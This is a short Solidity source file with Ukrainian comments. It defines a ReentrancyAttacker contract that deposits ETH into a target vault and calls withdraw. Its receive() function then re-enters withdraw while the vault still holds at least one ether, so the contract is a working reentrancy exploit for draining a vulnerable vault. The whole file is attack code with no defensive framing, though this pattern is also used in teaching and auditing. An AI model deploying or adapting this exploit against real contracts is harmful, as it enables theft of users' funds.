// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

contract ReentrancyAttacker {
    IVault public vault;

    constructor(address vaultAddress) {
        vault = IVault(vaultAddress);
    }

    // Запуск атаки
    function attack() external payable {
        require(msg.value > 0, "No ETH sent");
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    // Повторний виклик під час отримання ETH
    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            try vault.withdraw() {
            } catch {
            }
        }
    }
}
